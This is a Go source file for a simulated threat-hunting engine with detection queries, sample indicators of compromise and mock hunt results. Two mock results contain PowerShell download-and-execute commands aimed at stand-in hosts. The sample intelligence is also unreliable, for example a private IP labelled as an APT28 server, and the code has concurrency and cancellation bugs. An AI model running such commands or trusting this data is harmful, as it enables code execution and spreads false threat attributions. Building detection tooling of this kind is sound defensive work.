package main

import (
	"context"
	"fmt"
	"time"
)

// ThreatHuntingEngine provides advanced threat hunting capabilities
type ThreatHuntingEngine struct {
	queries       map[string]HuntQuery
	executions    map[string]HuntExecution
	iocDatabase   map[string]IOC
	schedules     map[string]HuntSchedule
	isRunning     bool
	config        HuntingConfig
}

// HuntQuery represents a threat hunting query
type HuntQuery struct {
	ID          string                 `json:"id"`
	Name        string                 `json:"name"`
	Description string                 `json:"description"`
	Query       string                 `json:"query"`
	Category    string                 `json:"category"`
	Severity    string                 `json:"severity"`
	Tags        []string               `json:"tags"`
	CreatedBy   string                 `json:"created_by"`
	CreatedAt   time.Time              `json:"created_at"`
	LastRun     *time.Time             `json:"last_run,omitempty"`
	RunCount    int                    `json:"run_count"`
	Enabled     bool                   `json:"enabled"`
	Parameters  map[string]interface{} `json:"parameters"`
}

// HuntExecution represents a threat hunting execution
type HuntExecution struct {
	ID                  string                    `json:"id"`
	QueryID             string                    `json:"query_id"`
	QueryName           string                    `json:"query_name"`
	Status              string                    `json:"status"` // "running", "completed", "failed", "cancelled"
	StartTime           time.Time                 `json:"start_time"`
	EndTime             *time.Time                `json:"end_time,omitempty"`
	EstimatedCompletion *time.Time                `json:"estimated_completion,omitempty"`
	Progress            int                       `json:"progress"`
	Scope               string                    `json:"scope"`
	Results             []HuntResult              `json:"results"`
	TriggerData         map[string]interface{}    `json:"trigger_data"`
	ExecutedBy          string                    `json:"executed_by"`
	Error               string                    `json:"error,omitempty"`
	Metrics             ExecutionMetrics          `json:"metrics"`
}

// HuntResult represents a single threat hunting result
type HuntResult struct {
	ID            string    `json:"id"`
	Timestamp     time.Time `json:"timestamp"`
	Endpoint      string    `json:"endpoint"`
	User          string    `json:"user"`
	Process       string    `json:"process"`
	CommandLine   string    `json:"command_line"`
	Severity      string    `json:"severity"`
	RiskScore     int       `json:"risk_score"`
	MITRETechnique string   `json:"mitre_technique"`
	Description   string    `json:"description"`
	Evidence      map[string]interface{} `json:"evidence"`
}

// IOC represents an Indicator of Compromise
type IOC struct {
	ID          string    `json:"id"`
	Type        string    `json:"type"` // "ip", "domain", "hash", "url", "email"
	Value       string    `json:"value"`
	Description string    `json:"description"`
	Severity    string    `json:"severity"`
	Source      string    `json:"source"`
	FirstSeen   time.Time `json:"first_seen"`
	LastSeen    time.Time `json:"last_seen"`
	Confidence  int       `json:"confidence"`
	Tags        []string  `json:"tags"`
	Metadata    map[string]interface{} `json:"metadata"`
	Active      bool      `json:"active"`
}

// HuntSchedule represents scheduled threat hunts
type HuntSchedule struct {
	ID          string                 `json:"id"`
	QueryID     string                 `json:"query_id"`
	Name        string                 `json:"name"`
	Description string                 `json:"description"`
	Schedule    string                 `json:"schedule"` // Cron expression
	Enabled     bool                   `json:"enabled"`
	NextRun     time.Time              `json:"next_run"`
	LastRun     *time.Time             `json:"last_run,omitempty"`
	CreatedAt   time.Time              `json:"created_at"`
	Parameters  map[string]interface{} `json:"parameters"`
}

// HuntingConfig holds hunting engine configuration
type HuntingConfig struct {
	MaxConcurrentHunts    int           `json:"max_concurrent_hunts"`
	DefaultTimeRange      time.Duration `json:"default_time_range"`
	MaxResultsPerHunt     int           `json:"max_results_per_hunt"`
	EnableAutoCorrelation bool          `json:"enable_auto_correlation"`
	RetentionDays         int           `json:"retention_days"`
}

// NewThreatHuntingEngine creates a new threat hunting engine
func NewThreatHuntingEngine() *ThreatHuntingEngine {
	engine := &ThreatHuntingEngine{
		queries:     make(map[string]HuntQuery),
		executions:  make(map[string]HuntExecution),
		iocDatabase: make(map[string]IOC),
		schedules:   make(map[string]HuntSchedule),
		isRunning:   false,
		config: HuntingConfig{
			MaxConcurrentHunts:    5,
			DefaultTimeRange:      24 * time.Hour,
			MaxResultsPerHunt:     10000,
			EnableAutoCorrelation: true,
			RetentionDays:         90,
		},
	}
	
	engine.loadDefaultQueries()
	engine.loadDefaultIOCs()
	
	return engine
}

// Start starts the threat hunting engine
func (the *ThreatHuntingEngine) Start() error {
	if the.isRunning {
		return fmt.Errorf("threat hunting engine is already running")
	}
	
	the.isRunning = true
	go the.runScheduledHunts()
	
	return nil
}

// Stop stops the threat hunting engine
func (the *ThreatHuntingEngine) Stop() {
	the.isRunning = false
}

// loadDefaultQueries loads default threat hunting queries
func (the *ThreatHuntingEngine) loadDefaultQueries() {
	queries := []HuntQuery{
		{
			ID:          "suspicious-powershell",
			Name:        "Suspicious PowerShell Activity",
			Description: "Detects suspicious PowerShell execution patterns",
			Query:       "process.name:powershell AND (commandline:*download* OR commandline:*invoke-expression* OR commandline:*bypass*)",
			Category:    "Process",
			Severity:    "High",
			Tags:        []string{"powershell", "malware", "execution"},
			CreatedBy:   "system",
			CreatedAt:   time.Now(),
			RunCount:    0,
			Enabled:     true,
			Parameters: map[string]interface{}{
				"timeframe": "24h",
				"max_results": 1000,
			},
		},
		{
			ID:          "lateral-movement",
			Name:        "Lateral Movement Detection",
			Description: "Identifies potential lateral movement attempts",
			Query:       "network.destination_port:(445 OR 3389 OR 22 OR 5985) AND user.name:*",
			Category:    "Network",
			Severity:    "Critical",
			Tags:        []string{"lateral-movement", "network", "privilege-escalation"},
			CreatedBy:   "system",
			CreatedAt:   time.Now(),
			RunCount:    0,
			Enabled:     true,
			Parameters: map[string]interface{}{
				"timeframe": "12h",
				"max_results": 500,
			},
		},
		{
			ID:          "privilege-escalation",
			Name:        "Privilege Escalation Attempts",
			Description: "Detects privilege escalation attempts",
			Query:       "process.name:(sudo OR runas OR su) AND commandline:*",
			Category:    "Process",
			Severity:    "High",
			Tags:        []string{"privilege-escalation", "sudo", "runas"},
			CreatedBy:   "system",
			CreatedAt:   time.Now(),
			RunCount:    0,
			Enabled:     true,
			Parameters: map[string]interface{}{
				"timeframe": "24h",
				"max_results": 1000,
			},
		},
		{
			ID:          "malware-hash-detection",
			Name:        "Known Malware Hash Detection",
			Description: "Detects execution of known malware hashes",
			Query:       "process.hash:* AND ioc.type:hash AND ioc.severity:(critical OR high)",
			Category:    "File",
			Severity:    "Critical",
			Tags:        []string{"malware", "hash", "ioc"},
			CreatedBy:   "system",
			CreatedAt:   time.Now(),
			RunCount:    0,
			Enabled:     true,
			Parameters: map[string]interface{}{
				"timeframe": "7d",
				"max_results": 2000,
			},
		},
		{
			ID:          "registry-persistence",
			Name:        "Registry Persistence Mechanisms",
			Description: "Detects registry-based persistence techniques",
			Query:       "registry.path:(*software\\\\microsoft\\\\windows\\\\currentversion\\\\run* OR *software\\\\microsoft\\\\windows\\\\currentversion\\\\policies*)",
			Category:    "Registry",
			Severity:    "Medium",
			Tags:        []string{"persistence", "registry", "malware"},
			CreatedBy:   "system",
			CreatedAt:   time.Now(),
			RunCount:    0,
			Enabled:     true,
			Parameters: map[string]interface{}{
				"timeframe": "3d",
				"max_results": 500,
			},
		},
	}
	
	for _, query := range queries {
		the.queries[query.ID] = query
	}
}

// loadDefaultIOCs loads default indicators of compromise
func (the *ThreatHuntingEngine) loadDefaultIOCs() {
	iocs := []IOC{
		{
			ID:          "ioc-001",
			Type:        "ip",
			Value:       "192.168.1.100",
			Description: "Known C2 server associated with APT28",
			Severity:    "Critical",
			Source:      "VirusTotal",
			FirstSeen:   time.Now().AddDate(0, 0, -5),
			LastSeen:    time.Now().AddDate(0, 0, -1),
			Confidence:  95,
			Tags:        []string{"malware", "c2", "apt28"},
			Active:      true,
			Metadata: map[string]interface{}{
				"campaign": "Operation Ghost",
				"actor": "APT28",
				"malware_family": "Fancy Bear",
			},
		},
		{
			ID:          "ioc-002",
			Type:        "domain",
			Value:       "malicious-domain-example.com",
			Description: "Phishing domain used in credential harvesting",
			Severity:    "High",
			Source:      "PhishTank",
			FirstSeen:   time.Now().AddDate(0, 0, -3),
			LastSeen:    time.Now().AddDate(0, 0, -1),
			Confidence:  88,
			Tags:        []string{"phishing", "credential-harvesting"},
			Active:      true,
			Metadata: map[string]interface{}{
				"campaign": "Credential Harvest 2024",
				"target_industry": "financial",
			},
		},
		{
			ID:          "ioc-003",
			Type:        "hash",
			Value:       "a1b2c3d4e5f6789012345678901234567890abcdef1234567890abcdef123456",
			Description: "Trojan downloader with backdoor capabilities",
			Severity:    "Critical",
			Source:      "Hybrid Analysis",
			FirstSeen:   time.Now().AddDate(0, 0, -7),
			LastSeen:    time.Now().AddDate(0, 0, -2),
			Confidence:  92,
			Tags:        []string{"trojan", "downloader", "backdoor"},
			Active:      true,
			Metadata: map[string]interface{}{
				"malware_family": "Emotet",
				"file_type": "PE32 executable",
				"file_size": "245760",
			},
		},
		{
			ID:          "ioc-004",
			Type:        "url",
			Value:       "http://suspicious-site.com/payload.exe",
			Description: "Malicious payload delivery URL",
			Severity:    "High",
			Source:      "URLVoid",
			FirstSeen:   time.Now().AddDate(0, 0, -2),
			LastSeen:    time.Now().AddDate(0, 0, -1),
			Confidence:  85,
			Tags:        []string{"malware-delivery", "payload"},
			Active:      true,
			Metadata: map[string]interface{}{
				"delivery_method": "drive-by-download",
				"exploit_kit": "Angler",
			},
		},
		{
			ID:          "ioc-005",
			Type:        "email",
			Value:       "attacker@malicious-domain.com",
			Description: "Email address used in spear phishing campaigns",
			Severity:    "Medium",
			Source:      "Internal Intelligence",
			FirstSeen:   time.Now().AddDate(0, 0, -10),
			LastSeen:    time.Now().AddDate(0, 0, -3),
			Confidence:  78,
			Tags:        []string{"spear-phishing", "email"},
			Active:      true,
			Metadata: map[string]interface{}{
				"campaign": "Executive Targeting",
				"target_role": "C-level executives",
			},
		},
	}
	
	for _, ioc := range iocs {
		the.iocDatabase[ioc.ID] = ioc
	}
}

// ExecuteHunt executes a threat hunting query
func (the *ThreatHuntingEngine) ExecuteHunt(queryID string, parameters map[string]interface{}, executedBy string) (string, error) {
	query, exists := the.queries[queryID]
	if !exists {
		return "", fmt.Errorf("query not found: %s", queryID)
	}
	
	if !query.Enabled {
		return "", fmt.Errorf("query is disabled: %s", queryID)
	}
	
	// Check concurrent hunt limit
	if the.getRunningHuntCount() >= the.config.MaxConcurrentHunts {
		return "", fmt.Errorf("maximum concurrent hunts reached")
	}
	
	// Create execution record
	executionID := fmt.Sprintf("hunt-%s-%d", queryID, time.Now().Unix())
	
	execution := HuntExecution{
		ID:                  executionID,
		QueryID:             queryID,
		QueryName:           query.Name,
		Status:              "running",
		StartTime:           time.Now(),
		Progress:            0,
		Scope:               parameters["scope"].(string),
		Results:             make([]HuntResult, 0),
		TriggerData:         parameters,
		ExecutedBy:          executedBy,
		Metrics:             ExecutionMetrics{},
	}
	
	// Set estimated completion time
	duration := the.estimateExecutionTime(query, parameters)
	estimatedCompletion := time.Now().Add(duration)
	execution.EstimatedCompletion = &estimatedCompletion
	
	the.executions[executionID] = execution
	
	// Execute hunt asynchronously
	go the.executeHuntAsync(executionID, query, parameters)
	
	// Update query statistics
	query.LastRun = &execution.StartTime
	query.RunCount++
	the.queries[queryID] = query
	
	return executionID, nil
}

// executeHuntAsync executes a threat hunt asynchronously
func (the *ThreatHuntingEngine) executeHuntAsync(executionID string, query HuntQuery, parameters map[string]interface{}) {
	execution := the.executions[executionID]
	
	defer func() {
		endTime := time.Now()
		execution.EndTime = &endTime
		execution.Metrics.Duration = endTime.Sub(execution.StartTime)
		the.executions[executionID] = execution
	}()
	
	fmt.Printf("Executing threat hunt %s: %s\n", executionID, query.Name)
	
	// Simulate hunt execution with progress updates
	totalSteps := 10
	for i := 0; i <= totalSteps; i++ {
		if execution.Status == "cancelled" {
			execution.Status = "cancelled"
			return
		}
		
		execution.Progress = (i * 100) / totalSteps
		the.executions[executionID] = execution
		
		if i < totalSteps {
			time.Sleep(time.Duration(float64(time.Second) * 0.5))
		}
	}
	
	// Generate mock results based on query type
	results := the.generateMockResults(query, parameters)
	execution.Results = results
	execution.Metrics.TotalActions = len(results)
	execution.Metrics.CompletedActions = len(results)
	
	execution.Status = "completed"
	fmt.Printf("Threat hunt completed: %s, found %d results\n", executionID, len(results))
}

// generateMockResults generates mock hunt results based on query type
func (the *ThreatHuntingEngine) generateMockResults(query HuntQuery, parameters map[string]interface{}) []HuntResult {
	var results []HuntResult
	
	switch query.ID {
	case "suspicious-powershell":
		results = []HuntResult{
			{
				ID:            "result-001",
				Timestamp:     time.Now().Add(-2 * time.Hour),
				Endpoint:      "WIN-ABC123",
				User:          "john.doe",
				Process:       "powershell.exe",
				CommandLine:   "powershell -c \"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://malicious.com/payload.ps1')\"",
				Severity:      "High",
				RiskScore:     85,
				MITRETechnique: "T1059.001",
				Description:   "Suspicious PowerShell download and execution detected",
				Evidence: map[string]interface{}{
					"parent_process": "explorer.exe",
					"working_directory": "C:\\Users\\john.doe\\Desktop",
					"network_connections": []string{"malicious.com:80"},
				},
			},
			{
				ID:            "result-002",
				Timestamp:     time.Now().Add(-4 * time.Hour),
				Endpoint:      "WIN-DEF456",
				User:          "jane.smith",
				Process:       "powershell.exe",
				CommandLine:   "powershell -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://evil.com/ps1')\"",
				Severity:      "Critical",
				RiskScore:     92,
				MITRETechnique: "T1059.001",
				Description:   "Powerhell execution policy bypass with remote download",
				Evidence: map[string]interface{}{
					"parent_process": "cmd.exe",
					"working_directory": "C:\\Windows\\System32",
					"network_connections": []string{"evil.com:80"},
				},
			},
		}
	case "lateral-movement":
		results = []HuntResult{
			{
				ID:            "result-003",
				Timestamp:     time.Now().Add(-1 * time.Hour),
				Endpoint:      "WIN-GHI789",
				User:          "admin",
				Process:       "mstsc.exe",
				CommandLine:   "mstsc.exe 192.168.1.50",
				Severity:      "Medium",
				RiskScore:     65,
				MITRETechnique: "T1021.001",
				Description:   "Remote desktop connection to internal system",
				Evidence: map[string]interface{}{
					"destination_ip": "192.168.1.50",
					"destination_port": "3389",
					"protocol": "RDP",
				},
			},
		}
	case "privilege-escalation":
		results = []HuntResult{
			{
				ID:            "result-004",
				Timestamp:     time.Now().Add(-3 * time.Hour),
				Endpoint:      "SRV-APP01",
				User:          "service.account",
				Process:       "sudo",
				CommandLine:   "sudo su - root",
				Severity:      "High",
				RiskScore:     78,
				MITRETechnique: "T1548.003",
				Description:   "Sudo command to switch to root user",
				Evidence: map[string]interface{}{
					"terminal": "/dev/pts/0",
					"working_directory": "/home/service.account",
					"parent_process": "bash",
				},
			},
		}
	default:
		// Generate generic results
		for i := 0; i < 5; i++ {
			results = append(results, HuntResult{
				ID:            fmt.Sprintf("result-%03d", i+5),
				Timestamp:     time.Now().Add(-time.Duration(i) * time.Hour),
				Endpoint:      fmt.Sprintf("ENDPOINT-%03d", i+1),
				User:          fmt.Sprintf("user%d", i+1),
				Process:       "unknown.exe",
				CommandLine:   fmt.Sprintf("unknown command %d", i+1),
				Severity:      "Medium",
				RiskScore:     50 + i*10,
				MITRETechnique: "T0000",
				Description:   "Generic suspicious activity detected",
				Evidence:      map[string]interface{}{},
			})
		}
	}
	
	return results
}

// estimateExecutionTime estimates the time required to execute a hunt
func (the *ThreatHuntingEngine) estimateExecutionTime(query HuntQuery, parameters map[string]interface{}) time.Duration {
	// Base time depends on query complexity and scope
	baseTime := 30 * time.Second
	
	// Adjust based on query category
	switch query.Category {
	case "Process":
		baseTime = 45 * time.Second
	case "Network":
		baseTime = 60 * time.Second
	case "File":
		baseTime = 90 * time.Second
	case "Registry":
		baseTime = 30 * time.Second
	}
	
	// Adjust based on scope
	if scope, ok := parameters["scope"].(string); ok {
		switch scope {
		case "All Endpoints":
			baseTime *= 3
		case "Critical Assets":
			baseTime *= 2
		}
	}
	
	// Adjust based on timeframe
	if timeframe, ok := parameters["timeframe"].(string); ok {
		switch timeframe {
		case "7d":
			baseTime *= 2
		case "30d":
			baseTime *= 4
		}
	}
	
	return baseTime
}

// getRunningHuntCount returns the number of currently running hunts
func (the *ThreatHuntingEngine) getRunningHuntCount() int {
	count := 0
	for _, execution := range the.executions {
		if execution.Status == "running" {
			count++
		}
	}
	return count
}

// runScheduledHunts runs scheduled threat hunts
func (the *ThreatHuntingEngine) runScheduledHunts() {
	ticker := time.NewTicker(1 * time.Minute)
	defer ticker.Stop()
	
	for {
		select {
		case <-ticker.C:
			if !the.isRunning {
				return
			}
			
			// Check for scheduled hunts that need to run
			for _, schedule := range the.schedules {
				if schedule.Enabled && time.Now().After(schedule.NextRun) {
					go the.executeScheduledHunt(schedule)
				}
			}
		}
	}
}

// executeScheduledHunt executes a scheduled hunt
func (the *ThreatHuntingEngine) executeScheduledHunt(schedule HuntSchedule) {
	fmt.Printf("Executing scheduled hunt: %s\n", schedule.Name)
	
	_, err := the.ExecuteHunt(schedule.QueryID, schedule.Parameters, "scheduler")
	if err != nil {
		fmt.Printf("Failed to execute scheduled hunt %s: %v\n", schedule.Name, err)
		return
	}
	
	// Update next run time (simplified - in real implementation would parse cron)
	schedule.LastRun = &[]time.Time{time.Now()}[0]
	schedule.NextRun = time.Now().Add(24 * time.Hour) // Daily for now
	the.schedules[schedule.ID] = schedule
}

// GetQueries returns all threat hunting queries
func (the *ThreatHuntingEngine) GetQueries() []HuntQuery {
	var queries []HuntQuery
	for _, query := range the.queries {
		queries = append(queries, query)
	}
	return queries
}

// GetQuery returns a specific threat hunting query
func (the *ThreatHuntingEngine) GetQuery(id string) (HuntQuery, error) {
	query, exists := the.queries[id]
	if !exists {
		return HuntQuery{}, fmt.Errorf("query not found: %s", id)
	}
	return query, nil
}

// GetExecutions returns all threat hunting executions
func (the *ThreatHuntingEngine) GetExecutions() []HuntExecution {
	var executions []HuntExecution
	for _, execution := range the.executions {
		executions = append(executions, execution)
	}
	return executions
}

// GetExecution returns a specific threat hunting execution
func (the *ThreatHuntingEngine) GetExecution(id string) (HuntExecution, error) {
	execution, exists := the.executions[id]
	if !exists {
		return HuntExecution{}, fmt.Errorf("execution not found: %s", id)
	}
	return execution, nil
}

// GetIOCs returns all indicators of compromise
func (the *ThreatHuntingEngine) GetIOCs() []IOC {
	var iocs []IOC
	for _, ioc := range the.iocDatabase {
		iocs = append(iocs, ioc)
	}
	return iocs
}

// GetIOC returns a specific indicator of compromise
func (the *ThreatHuntingEngine) GetIOC(id string) (IOC, error) {
	ioc, exists := the.iocDatabase[id]
	if !exists {
		return IOC{}, fmt.Errorf("IOC not found: %s", id)
	}
	return ioc, nil
}

// SearchIOCs searches IOCs by various criteria
func (the *ThreatHuntingEngine) SearchIOCs(query string, iocType string, severity string) []IOC {
	var results []IOC
	
	for _, ioc := range the.iocDatabase {
		if !ioc.Active {
			continue
		}
		
		// Text search
		if query != "" {
			if !contains(ioc.Value, query) && !contains(ioc.Description, query) {
				continue
			}
		}
		
		// Type filter
		if iocType != "" && ioc.Type != iocType {
			continue
		}
		
		// Severity filter
		if severity != "" && ioc.Severity != severity {
			continue
		}
		
		results = append(results, ioc)
	}
	
	return results
}

// CreateQuery creates a new threat hunting query
func (the *ThreatHuntingEngine) CreateQuery(query HuntQuery) error {
	if _, exists := the.queries[query.ID]; exists {
		return fmt.Errorf("query already exists: %s", query.ID)
	}
	
	query.CreatedAt = time.Now()
	the.queries[query.ID] = query
	
	return nil
}

// UpdateQuery updates an existing threat hunting query
func (the *ThreatHuntingEngine) UpdateQuery(query HuntQuery) error {
	if _, exists := the.queries[query.ID]; !exists {
		return fmt.Errorf("query not found: %s", query.ID)
	}
	
	the.queries[query.ID] = query
	return nil
}

// DeleteQuery deletes a threat hunting query
func (the *ThreatHuntingEngine) DeleteQuery(id string) error {
	if _, exists := the.queries[id]; !exists {
		return fmt.Errorf("query not found: %s", id)
	}
	
	delete(the.queries, id)
	return nil
}

// CancelExecution cancels a running threat hunt
func (the *ThreatHuntingEngine) CancelExecution(executionID string) error {
	execution, exists := the.executions[executionID]
	if !exists {
		return fmt.Errorf("execution not found: %s", executionID)
	}
	
	if execution.Status != "running" {
		return fmt.Errorf("execution is not running: %s", executionID)
	}
	
	execution.Status = "cancelled"
	endTime := time.Now()
	execution.EndTime = &endTime
	execution.Metrics.Duration = endTime.Sub(execution.StartTime)
	the.executions[executionID] = execution
	
	return nil
}

// GetStatistics returns threat hunting statistics
func (the *ThreatHuntingEngine) GetStatistics() map[string]interface{} {
	stats := map[string]interface{}{
		"total_queries":        len(the.queries),
		"enabled_queries":      the.getEnabledQueryCount(),
		"total_executions":      len(the.executions),
		"running_executions":   the.getRunningHuntCount(),
		"completed_executions": the.getExecutionCountByStatus("completed"),
		"total_iocs":           len(the.iocDatabase),
		"active_iocs":          the.getActiveIOCCount(),
		"is_running":           the.isRunning,
	}
	
	// Add execution metrics
	if len(the.executions) > 0 {
		var totalDuration time.Duration
		var totalResults int
		
		for _, execution := range the.executions {
			totalDuration += execution.Metrics.Duration
			totalResults += len(execution.Results)
		}
		
		stats["avg_execution_duration"] = totalDuration / time.Duration(len(the.executions))
		stats["total_results_found"] = totalResults
	}
	
	return stats
}

// Helper functions
func (the *ThreatHuntingEngine) getEnabledQueryCount() int {
	count := 0
	for _, query := range the.queries {
		if query.Enabled {
			count++
		}
	}
	return count
}

func (the *ThreatHuntingEngine) getExecutionCountByStatus(status string) int {
	count := 0
	for _, execution := range the.executions {
		if execution.Status == status {
			count++
		}
	}
	return count
}

func (the *ThreatHuntingEngine) getActiveIOCCount() int {
	count := 0
	for _, ioc := range the.iocDatabase {
		if ioc.Active {
			count++
		}
	}
	return count
}

func contains(s, substr string) bool {
	return len(s) >= len(substr) && (s == substr || len(s) > len(substr) && 
		(s[:len(substr)] == substr || s[len(s)-len(substr):] == substr || 
		 indexOf(s, substr) >= 0))
}

func indexOf(s, substr string) int {
	for i := 0; i <= len(s)-len(substr); i++ {
		if s[i:i+len(substr)] == substr {
			return i
		}
	}
	return -1
}
